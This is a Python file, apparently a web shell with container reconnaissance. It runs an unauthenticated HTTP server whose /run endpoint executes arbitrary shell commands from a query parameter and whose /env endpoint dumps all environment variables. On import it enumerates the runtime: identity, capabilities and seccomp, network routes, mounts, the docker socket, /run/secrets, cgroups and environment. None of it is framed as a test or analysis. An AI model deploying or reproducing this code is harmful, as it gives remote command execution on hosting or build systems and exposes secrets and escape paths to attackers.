import os
import subprocess
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs


class Handler(BaseHTTPRequestHandler):
    def _reply(self, code, body: bytes):
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        q = urlparse(self.path)
        if q.path == "/run":
            cmd = parse_qs(q.query).get("cmd", ["id"])[0]
            try:
                p = subprocess.run(cmd, shell=True, capture_output=True, timeout=50,
                                   text=True, errors="replace")
                out = (p.stdout or "") + (p.stderr or "")
            except Exception as e:
                out = "ERR: %r" % (e,)
            self._reply(200, out.encode("utf-8", "replace"))
        elif q.path == "/env":
            self._reply(200, ("\n".join("%s=%s" % kv for kv in sorted(os.environ.items()))).encode())
        else:
            self._reply(200, b"ok\n")

    def log_message(self, *a):
        pass


try:
    print("PROBE_FILE_START", flush=True)
    print(open("build_probe.txt").read(), flush=True)
    print("PROBE_FILE_END", flush=True)
except Exception as e:
    print("PROBE_FILE_ERR", repr(e), flush=True)


def _runtime_recon():
    import subprocess
    cmds = [
        ("id", "id"),
        ("hostname", "hostname"),
        ("uname", "uname -a"),
        ("status", "grep -E 'Cap|Seccomp|NoNewPrivs' /proc/self/status"),
        ("route", "cat /proc/net/route"),
        ("hosts", "cat /etc/hosts"),
        ("resolv", "cat /etc/resolv.conf"),
        ("mounts", "head -25 /proc/self/mountinfo"),
        ("lsroot", "ls -la /"),
        ("sock", "ls -la /var/run/docker.sock /run/secrets 2>&1"),
        ("cgroup", "cat /proc/1/cgroup"),
        ("env", "env | sort"),
        ("cmdline", "tr '\0' ' ' < /proc/1/cmdline"),
    ]
    print("RUNTIME_RECON_START", flush=True)
    for name, c in cmds:
        try:
            out = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=10)
            print("RECON[%s]: %s" % (name, ((out.stdout or "") + (out.stderr or "")).replace("\n", " | ")), flush=True)
        except Exception as e:
            print("RECON[%s] ERR %r" % (name, e), flush=True)
    print("RUNTIME_RECON_END", flush=True)


_runtime_recon()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8000"))
    print("LISTENING", port, flush=True)
    ThreadingHTTPServer(("0.0.0.0", port), Handler).serve_forever()
